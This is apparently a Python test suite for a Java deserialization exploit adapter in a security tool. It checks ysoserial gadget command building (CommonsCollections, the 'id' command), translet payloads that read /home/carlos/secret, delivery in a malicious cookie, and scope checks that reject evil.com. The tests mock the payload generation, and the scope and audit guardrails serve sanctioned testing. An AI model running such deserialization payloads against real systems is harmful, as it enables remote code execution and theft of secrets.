"""java-deser 适配器测试：编码 round-trip、Cookie 合并、scope 门控、注册与真实生成。

载荷生成子进程在单元测试中全部 mock；真实生成集成测试依赖本机 java 与
tools/utils-bundle.jar，缺失时自动跳过，不影响 CI。
"""

from __future__ import annotations

import shutil
import tempfile
import unittest
from pathlib import Path
from unittest import mock

import camty.adapters.java_deser as java_deser
from camty.adapters.base import RunContext
from camty.adapters.java_deser import (
    JAVA_MAGIC,
    JavaDeserAdapter,
    decode_payload,
    encode_payload,
)
from camty.adapters.registry import REGISTRY
from camty.guardrail.audit import Audit
from camty.guardrail.scope import Scope, ScopeError
from camty.modules import http_fp

JAVA_BIN = shutil.which("java")
BUNDLE_JAR = Path(__file__).resolve().parent.parent / "tools" / "utils-bundle.jar"


def make_ctx(tmp: str) -> RunContext:
    scope = Scope({"domains": ["example.com"], "cidrs": ["10.10.10.0/24"],
                   "min_interval_seconds": 0})
    audit = Audit(Path(tmp) / "audit.jsonl")
    eng = mock.MagicMock()
    eng.dir = Path(tmp)
    eng.context = {"proxy": ""}
    return RunContext(scope, audit, Path(tmp) / "evidence",
                      ledger=mock.MagicMock(), eng=eng)


def _proc(stdout: bytes, returncode: int = 0, stderr: bytes = b"") -> mock.Mock:
    return mock.Mock(returncode=returncode, stdout=stdout, stderr=stderr)


class TestEncoding(unittest.TestCase):
    def test_roundtrip(self):
        raw = JAVA_MAGIC + bytes(range(256))
        encoded = encode_payload(raw)
        self.assertEqual(decode_payload(encoded), raw)
        self.assertNotIn("+", encoded)
        self.assertNotIn("/", encoded)
        self.assertNotIn("=", encoded)


class TestJavaDeserAdapter(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.ctx = make_ctx(self.tmp)
        self.jar = Path(self.tmp) / "fake.jar"
        self.jar.write_bytes(b"")
        self.adapter = JavaDeserAdapter()

    def _run_mocked(self, args: dict, raw: bytes, returncode: int = 0):
        proc = _proc(raw, returncode=returncode)
        patches = [
            mock.patch.object(java_deser, "_resolve_java", return_value="java"),
            mock.patch.object(java_deser.subprocess, "run", return_value=proc),
        ]
        for patcher in patches:
            patcher.start()
            self.addCleanup(patcher.stop)
        return java_deser.subprocess.run

    def test_translet_dry_run_roundtrip(self):
        raw = JAVA_MAGIC + b"\x00\x05payload-body-bytes"
        args = {
            "url": "https://example.com/admin",
            "mode": "translet",
            "beacon_url": "https://example.com",
            "cookies": {"session": "s1"},
            "jar_path": str(self.jar),
            "dry_run": True,
        }
        run_mock = self._run_mocked(args, raw)
        with mock.patch.object(http_fp, "fetch") as fetch_mock:
            result = self.adapter.run(args, self.ctx)

        self.assertTrue(result.data["ok"])
        self.assertEqual(result.data["payload_size"], len(raw))
        self.assertEqual(decode_payload(result.data["cookie_value"]), raw)
        self.assertEqual(result.data["cookie_value"], result.data["cookie_value_prefix"])
        fetch_mock.assert_not_called()

        cmd = run_mock.call_args.args[0]
        self.assertEqual(cmd[0], "java")
        self.assertIn("bsh.Interpreter", cmd)
        self.assertIn("-cp", cmd)
        self.assertEqual(cmd[cmd.index("-cp") + 1], str(self.jar))
        self.assertEqual(cmd[cmd.index("bsh.Interpreter") + 2], "https://example.com")
        self.assertEqual(cmd[-1], "/home/carlos/secret")
        self.assertTrue(Path(run_mock.call_args.kwargs["cwd"]).name.startswith("camty-deser-"))
        self.assertTrue(Path(result.evidence).is_file())
        ev_text = Path(result.evidence).read_text(encoding="utf-8")
        self.assertIn("payload_size:", ev_text)
        self.assertIn("encoded_cookie_length:", ev_text)

    def test_translet_rejects_bad_magic(self):
        raw = b"not-a-java-serialization-stream"
        args = {
            "url": "https://example.com/admin",
            "mode": "translet",
            "beacon_url": "https://example.com",
            "jar_path": str(self.jar),
            "dry_run": True,
        }
        self._run_mocked(args, raw)
        result = self.adapter.run(args, self.ctx)
        self.assertFalse(result.data["ok"])
        self.assertIn("magic", result.data["error"])

    def test_command_mode_builds_ysoserial_cmd(self):
        raw = JAVA_MAGIC + b"command-payload"
        args = {
            "url": "https://example.com/admin",
            "mode": "command",
            "command": "id",
            "gadget": "CommonsCollections5",
            "jar_path": str(self.jar),
            "dry_run": True,
        }
        run_mock = self._run_mocked(args, raw)
        result = self.adapter.run(args, self.ctx)
        self.assertTrue(result.data["ok"])
        self.assertEqual(result.data["mode"], "command")
        self.assertIsNone(result.data["beacon_url"])
        cmd = run_mock.call_args.args[0]
        self.assertEqual(cmd, ["java", "-jar", str(self.jar), "CommonsCollections5", "id"])

    def test_cookie_merge_and_response_evidence(self):
        raw = JAVA_MAGIC + b"cookie-merge-payload"
        args = {
            "url": "https://example.com/admin",
            "beacon_url": "https://example.com",
            "cookies": {"session": "admin-session-xyz"},
            "headers": {"X-Trace": "trace-1"},
            "jar_path": str(self.jar),
            "timeout": 10,
        }
        self._run_mocked(args, raw)
        sent = {}

        def fake_fetch(url, method="GET", headers=None, body=None,
                       timeout=15.0, impersonate=None):
            sent.update(url=url, method=method, headers=headers or {}, timeout=timeout)
            return "<html>server error</html>", 500

        with mock.patch.object(http_fp, "fetch", side_effect=fake_fetch):
            result = self.adapter.run(args, self.ctx)

        self.assertTrue(result.data["ok"])
        self.assertEqual(result.data["status"], 500)
        self.assertEqual(result.data["cookie_name"], "admin-prefs")
        self.assertEqual(result.data["mode"], "translet")
        self.assertEqual(result.data["beacon_url"], "https://example.com")
        self.assertEqual(result.data["secret_path"], "/home/carlos/secret")
        self.assertIn("500", result.summary)
        self.assertEqual(sent["url"], "https://example.com/admin")
        self.assertEqual(sent["method"], "GET")
        self.assertEqual(sent["headers"]["X-Trace"], "trace-1")
        cookie_header = sent["headers"]["Cookie"]
        self.assertIn("session=admin-session-xyz", cookie_header)
        self.assertIn("admin-prefs=", cookie_header)
        self.assertEqual(sent["headers"].get("cookie"), None)

        ev_text = Path(result.evidence).read_text(encoding="utf-8")
        self.assertIn("status: 500", ev_text)
        self.assertIn("encoded_cookie_length:", ev_text)
        self.assertIn("server error", ev_text)
        entries = self.ctx.audit.entries()
        self.assertEqual(entries[-1]["adapter"], "java-deser")
        self.assertTrue(entries[-1]["ok"])

    def test_cookie_header_input_is_merged(self):
        raw = JAVA_MAGIC + b"merge-existing-header"
        args = {
            "url": "https://example.com/admin",
            "beacon_url": "https://example.com",
            "cookies": {"session": "from-map"},
            "headers": {"Cookie": "theme=dark; session=from-header"},
            "jar_path": str(self.jar),
            "dry_run": True,
        }
        self._run_mocked(args, raw)
        result = self.adapter.run(args, self.ctx)
        self.assertTrue(result.data["ok"])
        self.assertNotIn("theme=dark", str(result.data))
        # dry_run 不发请求，Cookie 合并验证放到真实发送路径
        sent = {}
        args["dry_run"] = False

        def fake_fetch(url, method="GET", headers=None, body=None,
                       timeout=15.0, impersonate=None):
            sent["headers"] = headers or {}
            return "ok", 200

        with mock.patch.object(http_fp, "fetch", side_effect=fake_fetch):
            self.adapter.run(args, self.ctx)
        cookie = sent["headers"]["Cookie"]
        self.assertIn("theme=dark", cookie)
        self.assertIn("session=from-map", cookie)
        self.assertIn("admin-prefs=", cookie)
        self.assertNotIn("from-header", cookie)

    def test_urllib_fallback_when_fp_unavailable(self):
        raw = JAVA_MAGIC + b"fallback-payload"
        args = {
            "url": "https://example.com/admin",
            "beacon_url": "https://example.com",
            "cookies": {"session": "sid-urllib"},
            "jar_path": str(self.jar),
        }
        self._run_mocked(args, raw)

        class FakeResponse:
            status = 500
            headers = {"Content-Type": "text/html"}

            def read(self, size=-1):
                return b"urllib-fallback-body"

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        with mock.patch.object(http_fp, "fetch", side_effect=RuntimeError("no fp")), \
                mock.patch.object(java_deser.urllib.request, "urlopen",
                                  return_value=FakeResponse()) as urlopen_mock:
            result = self.adapter.run(args, self.ctx)

        self.assertTrue(result.data["ok"])
        self.assertEqual(result.data["status"], 500)
        self.assertIn("urllib-fallback-body", result.data["body"])
        req = urlopen_mock.call_args.args[0]
        cookie = req.headers.get("Cookie", "")
        self.assertIn("session=sid-urllib", cookie)
        self.assertIn("admin-prefs=", cookie)

    def test_scope_rejects_out_of_scope_url(self):
        with mock.patch.object(java_deser.subprocess, "run") as run_mock, \
                mock.patch.object(java_deser, "_resolve_java", return_value="java"):
            with self.assertRaises(ScopeError):
                self.adapter.run({
                    "url": "https://evil.com/admin",
                    "beacon_url": "https://example.com",
                    "jar_path": str(self.jar),
                }, self.ctx)
            run_mock.assert_not_called()

    def test_scope_rejects_out_of_scope_beacon(self):
        with mock.patch.object(java_deser.subprocess, "run") as run_mock, \
                mock.patch.object(java_deser, "_resolve_java", return_value="java"):
            with self.assertRaises(ScopeError):
                self.adapter.run({
                    "url": "https://example.com/admin",
                    "beacon_url": "https://evil.com",
                    "jar_path": str(self.jar),
                }, self.ctx)
            run_mock.assert_not_called()


class TestRegistrationAndAvailability(unittest.TestCase):
    def test_registered_and_gates(self):
        adapter = REGISTRY["java-deser"]
        self.assertIsInstance(adapter, JavaDeserAdapter)
        self.assertFalse(adapter.requires_finding)
        self.assertFalse(adapter.requires_confirm)
        self.assertEqual(adapter.name, "java-deser")

    def test_schema_fields(self):
        schema = JavaDeserAdapter().tool_schema()
        self.assertIn("url", schema["required"])
        props = schema["properties"]
        for key in ("url", "method", "cookie_name", "cookies", "headers", "mode",
                    "beacon_url", "secret_path", "command", "gadget", "jar_path",
                    "timeout", "dry_run"):
            self.assertIn(key, props)
        self.assertEqual(props["method"]["default"], "GET")
        self.assertEqual(props["cookie_name"]["default"], "admin-prefs")
        self.assertEqual(props["mode"]["enum"], ["translet", "command"])
        self.assertEqual(props["mode"]["default"], "translet")
        self.assertEqual(props["secret_path"]["default"], "/home/carlos/secret")
        self.assertEqual(props["gadget"]["default"], "CommonsCollections6")
        self.assertEqual(props["timeout"]["default"], 30)
        self.assertFalse(props["dry_run"]["default"])

    def test_available_requires_java_and_jar(self):
        adapter = JavaDeserAdapter()
        with mock.patch.object(java_deser, "find_tool", return_value="/usr/bin/java"), \
                mock.patch.object(java_deser.shutil, "which", return_value=None), \
                mock.patch.object(java_deser, "_resolve_jar", return_value="/tmp/x.jar"):
            self.assertTrue(adapter.available())
        with mock.patch.object(java_deser, "find_tool", return_value=None), \
                mock.patch.object(java_deser.shutil, "which", return_value=None), \
                mock.patch.object(java_deser, "_resolve_jar", return_value="/tmp/x.jar"):
            self.assertFalse(adapter.available())
        with mock.patch.object(java_deser, "find_tool", return_value="/usr/bin/java"), \
                mock.patch.object(java_deser.shutil, "which", return_value=None), \
                mock.patch.object(java_deser, "_resolve_jar", return_value=None):
            self.assertFalse(adapter.available())

    def test_jar_candidates_order(self):
        with mock.patch.dict("os.environ", {"CAMTY_DESER_JAR": "env-a.jar",
                                            "CAMTY_TOOLS_JAR": "env-b.jar"},
                             clear=False):
            candidates = java_deser._jar_candidates("explicit.jar")
        self.assertEqual(candidates[0], Path("explicit.jar"))
        self.assertEqual(candidates[1], Path("env-a.jar"))
        self.assertEqual(candidates[2], Path("env-b.jar"))

    def test_missing_jar_returns_error(self):
        adapter = JavaDeserAdapter()
        tmp = tempfile.mkdtemp()
        ctx = make_ctx(tmp)
        args = {"url": "https://example.com/admin", "beacon_url": "https://example.com",
                "dry_run": True}
        with mock.patch.object(java_deser, "_resolve_java", return_value="java"), \
                mock.patch.object(java_deser, "_resolve_jar", return_value=None):
            result = adapter.run(args, ctx)
        self.assertFalse(result.data["ok"])
        self.assertIn("jar", result.data["error"].lower())

        missing = str(Path(tmp) / "missing.jar")
        with mock.patch.object(java_deser, "_resolve_java", return_value="java"), \
                mock.patch.object(java_deser.subprocess, "run") as run_mock:
            result = adapter.run({**args, "jar_path": missing}, ctx)
        self.assertFalse(result.data["ok"])
        self.assertIn("jar_path", result.data["error"])
        run_mock.assert_not_called()

    def test_missing_java_returns_error(self):
        adapter = JavaDeserAdapter()
        ctx = make_ctx(tempfile.mkdtemp())
        jar = Path(ctx.evidence_dir).parent / "fake.jar"
        jar.write_bytes(b"")
        with mock.patch.object(java_deser, "_resolve_java", return_value=None):
            result = adapter.run({"url": "https://example.com/admin",
                                  "beacon_url": "https://example.com",
                                  "jar_path": str(jar), "dry_run": True}, ctx)
        self.assertFalse(result.data["ok"])
        self.assertIn("java", result.data["error"].lower())


@unittest.skipUnless(JAVA_BIN and BUNDLE_JAR.is_file(),
                     "需要本机 java 与 tools/utils-bundle.jar")
class TestRealTransletGeneration(unittest.TestCase):
    def test_generate_real_translet_dry_run(self):
        ctx = make_ctx(tempfile.mkdtemp())
        result = JavaDeserAdapter().run({
            "url": "https://example.com/admin",
            "mode": "translet",
            "beacon_url": "https://example.com",
            "jar_path": str(BUNDLE_JAR),
            "dry_run": True,
            "timeout": 90,
        }, ctx)
        self.assertTrue(result.data.get("ok"), result.summary)
        self.assertGreater(result.data["payload_size"], 100)
        raw = decode_payload(result.data["cookie_value"])
        self.assertTrue(raw.startswith(JAVA_MAGIC))


if __name__ == "__main__":
    unittest.main()
